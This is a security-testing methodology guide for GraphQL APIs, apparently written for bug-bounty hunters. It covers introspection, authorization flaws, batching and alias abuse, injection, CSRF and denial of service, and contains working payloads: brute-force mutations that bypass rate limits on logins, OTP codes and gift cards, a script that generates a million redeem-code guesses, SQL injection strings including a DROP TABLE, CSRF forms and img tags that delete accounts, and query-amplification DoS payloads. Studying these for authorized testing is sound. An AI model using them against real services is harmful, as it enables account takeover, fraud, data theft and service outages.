# GraphQL Security Testing

## Overview
GraphQL is a query language for APIs that lets clients specify exactly the data they need. Security issues arise from introspection exposure, missing authorization, query complexity attacks, injection, and batch request abuse.

---

## Why It Happens
- Introspection left enabled in production — exposes full schema
- Authorization applied at the resolver level inconsistently
- No query depth or complexity limits — DoS via deeply nested queries
- Batch queries allow bypassing rate limits
- Mutations accepted without CSRF protection
- Field-level access control not implemented

---

## Testing Mindset
- GraphQL is not REST — a single endpoint handles all operations
- Introspection is your roadmap: it reveals every type, field, mutation, and query available
- Even if introspection is disabled, field suggestions still work in many implementations
- Authorization in GraphQL is tricky — each resolver must implement its own checks
- Think about horizontal access (query another user's data) and vertical access (admin mutations)

---

## Where To Test
- `/graphql`
- `/api/graphql`
- `/v1/graphql`
- `/query`
- `/gql`
- Also check POST to `/graphql` and GET with `?query=` parameter

---

## Testing Methodology

### Step 1 — Detect GraphQL
Probe the endpoint:
```json
{"query": "{__typename}"}
```
Expected response: `{"data": {"__typename": "Query"}}`

Also try sending a malformed query — GraphQL errors are distinctive.

### Step 2 — Run Introspection
```json
{
  "query": "{ __schema { queryType { name } types { name kind fields { name type { name kind } } } mutationType { name } } }"
}
```

Or use InQL Burp extension to run and visualize introspection automatically.

**If introspection is disabled, try field suggestions:**
```json
{"query": "{ user { passwor } }"}
```
Response: `"Did you mean 'password'?"` — field names leak even without introspection.

### Step 3 — Enumerate Queries and Mutations
After introspection:
- Identify all `Query` fields — potential IDOR targets
- Identify all `Mutation` fields — state-changing operations
- Look for admin/internal queries: `adminUsers`, `deleteUser`, `updateRole`

### Step 4 — Test Authorization on Every Operation
For each query and mutation:
- Test as an authenticated regular user
- Test as an unauthenticated user (remove auth header)
- Test with another user's ID in arguments

```graphql
# Access another user's private data
query {
  user(id: "victim_user_id") {
    email
    phone
    paymentMethods { cardNumber }
  }
}
```

### Step 5 — Test Batch Query Abuse
GraphQL allows multiple operations in one request:
```json
[
  {"query": "mutation { login(email: \"test@test.com\", password: \"pass1\") { token } }"},
  {"query": "mutation { login(email: \"test@test.com\", password: \"pass2\") { token } }"},
  ...
]
```
Send 100+ login attempts in a single HTTP request to bypass per-request rate limiting → brute force.

### Step 6 — Test Query Depth / Complexity Attack
Deeply nested queries that can cause server overload:
```graphql
query {
  user {
    friends {
      friends {
        friends {
          friends {
            friends { id email }
          }
        }
      }
    }
  }
}
```
Also try circular references if the schema allows them.

### Step 7 — Test GraphQL Injection
Inject into string arguments:
```graphql
{ user(name: "test' OR 1=1--") { id email } }
{ searchProduct(query: "'; DROP TABLE products--") { id } }
```

### Step 8 — CSRF on GraphQL Mutations
Many GraphQL endpoints accept `application/x-www-form-urlencoded` or `text/plain` — if so, GraphQL mutations are CSRF-vulnerable:
```html
<form action="https://target.com/graphql" method="POST">
  <input name="query" value='mutation { deleteAccount(id: "victim_id") }'>
</form>
```

### Step 9 — Information Disclosure via Errors
```graphql
{ user(id: null) { email } }
{ user(id: "' OR 1=1") { email } }
```
Error messages may reveal: DB type, table names, internal field names, stack traces.

### Step 10 — Aliases for Rate Limit Bypass
Use aliases to send multiple operations in one request:
```graphql
{
  a1: user(id: "1") { email }
  a2: user(id: "2") { email }
  a3: user(id: "3") { email }
}
```
Fetches data for many users in one request — may bypass per-request rate limits.

### Step 11 — Alias-Based Rate-Limit Bypass on Mutations
The highest-value alias trick: pack 100+ aliased *mutations* into **one** HTTP request so per-request throttling (and often anti-brute counters) sees a single call:
```graphql
mutation {
  a1: login(user:"victim", pass:"0001"){ token }
  a2: login(user:"victim", pass:"0002"){ token }
  a3: login(user:"victim", pass:"0003"){ token }
  # ... up to a10000: ...
}
```
Applies equally to: OTP/2FA code submission, coupon/gift-card redemption, password-reset code checks, invite acceptance, vote/like abuse. Generate the body with a script:
```bash
python3 -c 'print("mutation{"+"".join(f"a{i}:redeemCode(code:\"{i:06d}\"){{ok}}\n" for i in range(1000000))+"}")'
```
Watch for the one alias that returns success among the failures.

### Step 12 — Array Batching Abuse
Distinct from aliases — send a JSON **array** of independent operations; many servers process all before any rate check:
```json
[
  {"query":"mutation{redeemCode(code:\"000001\"){ok}}"},
  {"query":"mutation{redeemCode(code:\"000002\"){ok}}"},
  {"query":"mutation{redeemCode(code:\"000003\"){ok}}"}
]
```
- Test both alias batching (Step 11) and array batching (Step 12) — a server may limit one but not the other
- Mix queries + mutations in one array to probe inconsistent authz

### Step 13 — Field Stuffing & Directive Overloading (DoS)
Amplify work without needing deep nesting:
```graphql
# Field duplication via aliases — resolver runs N times
query { a1:me{id} a2:me{id} a3:me{id} ... a10000:me{id} }

# @skip/@include overloading — thousands of directives per field
query { user { id @include(if:true) @include(if:true) @include(if:true) ... } }

# Duplicate the same expensive field under many aliases
query { x1:search(q:"a"){...} x2:search(q:"a"){...} ... }
```
- Combined with any resolver that hits the DB/an external API, this is a cheap amplification DoS even where depth limits exist
- Also test fragment cycling and `__typename` spam

### Step 14 — Mutation/Field Guessing When Introspection Is Off
No introspection ≠ no schema discovery:
- **Field suggestions** (Step 2) leak names one char at a time — automate with `clairvoyance` to rebuild the schema from a wordlist
- Brute common mutation names directly and read the error (a known mutation errors on *arguments*, an unknown one errors as "Cannot query field"):
```graphql
mutation { deleteUser }          # "field 'deleteUser' missing argument" ⇒ exists
mutation { makeAdmin }
mutation { resetPassword }
mutation { impersonate }
```
- Seed wordlists with common verbs × nouns (`create/update/delete/promote/disable` × `User/Account/Role/Payment`)

### Step 15 — CSRF via GET Query
If the endpoint accepts queries over **GET** (`?query=`), state-changing mutations become CSRF-able with a simple URL/`<img>` — no form or content-type trick needed:
```
https://target.com/graphql?query=mutation{deleteAccount(id:"victim")}
<img src="https://target.com/graphql?query=mutation%7BdeleteAccount%7D">
```
- Confirm mutations (not just queries) are reachable via GET — many frameworks allow queries but *should* reject mutations over GET; if they don't, it's CSRF
- Also retest the `text/plain` / `x-www-form-urlencoded` POST CSRF from Step 8

---

## Practical Test Cases

- `{__schema {...}}` — introspection enabled?
- Unauthenticated query: `{users { email password }}` — accessible without auth?
- IDOR: `{user(id: "other_user_id") {email phone}}` — other user's data returned?
- Admin mutation without privilege: `mutation {promoteUser(id: "my_id", role: "ADMIN")}`
- Batch brute force: 100 login mutations in one array request
- Depth attack: 10 levels of nested user.friends.friends.friends
- Introspection disabled → field suggestion: `{use {id}}` → "Did you mean 'user'?"
- Aliases: fetch 50 users by ID in one query via aliases
- Change `Content-Type` to `text/plain` and test CSRF on mutations
- SQLi in filter argument: `{users(filter: "1' OR 1=1--") {id}}`
- 100+ aliased `login`/`redeemCode`/`verifyOtp` mutations in one request → rate-limit/brute bypass
- JSON array of 100 mutation objects → array-batching brute force
- `a1:me{id} ... a5000:me{id}` field stuffing + repeated `@include(if:true)` → amplification DoS
- Introspection off: brute `mutation{makeAdmin}` / `mutation{resetPassword}` and read the argument-vs-field error
- GET `?query=mutation{deleteAccount}` and `<img src=...>` → CSRF on a state-changing mutation

---

## Burp Suite Testing

- **InQL extension**: full introspection visualization, auto-generates queries for every operation
- **Repeater**: manually craft and test individual queries
- **Scanner**: may detect basic GraphQL issues (introspection, injection)
- **Intruder**: fuzz ID arguments with numeric ranges

---

## Automation Ideas

- **InQL** (Burp extension) — best GraphQL testing tool
- `graphql-cop` — security auditing tool for GraphQL APIs
  ```bash
  python3 -m graphql_cop -t https://target.com/graphql -H "Authorization: Bearer TOKEN"
  ```
- `clairvoyance` — reconstruct schema when introspection is disabled
  ```bash
  python3 -m clairvoyance -u https://target.com/graphql -w wordlist.txt
  ```
- Nuclei: `nuclei -t exposures/apis/graphql-introspection.yaml`

---

## Common Developer Mistakes

- Leaving introspection enabled in production
- Implementing auth in middleware but not per-resolver (one misconfigured resolver = data leak)
- No query depth or complexity limits
- Batched queries not rate-limited separately from single queries
- Relying on field selection to hide sensitive data (hidden fields still queryable if resolver is accessible)

---

## Real Bug Bounty Scenarios

- **Admin mutations accessible to users**: introspection reveals `mutation { deleteUser(id: "...") }` — works with regular user token
- **Batch brute force**: login mutation wrapped in 200-element array → rate limit bypassed → credential brute force
- **IDOR via query**: `{order(id: "other_user_order_id")}` returns full order details including PII
- **Introspection leaks internal schema**: production server has introspection enabled → full data model exposed including undocumented admin operations
- **Alias OTP brute**: 2FA verify mutation aliased 10,000× in a single request bypasses the per-request attempt limiter → account takeover
- **Gift-card drain via batching**: array of redeem mutations processed before rate checking lets an attacker enumerate valid codes
- **Mutation guessing with introspection off**: brute-forcing mutation names reveals `impersonateUser`, callable by a regular user
- **GET CSRF**: `/graphql?query=mutation{...}` reachable over GET → `<img>` tag triggers a state change in the victim's session
- **Directive DoS**: a query with thousands of `@include` directives on an expensive resolver exhausts CPU with a tiny payload

---

## Chaining Opportunities

- **GraphQL IDOR + PII Disclosure**
- **GraphQL Batch + Brute Force → ATO**
- **GraphQL Complexity + DoS**
- **GraphQL Injection → SQLi**
- **GraphQL CSRF → State-Changing Mutations**

---

## Reporting Notes

- **Impact**: depends on finding — IDOR = data breach; admin mutation = P1; batch brute force = P2
- **Evidence**: full query, response showing unauthorized data or action
- **Severity**: P1 for admin access or ATO; P2 for PII access; P3 for introspection; P3-P4 for complexity DoS
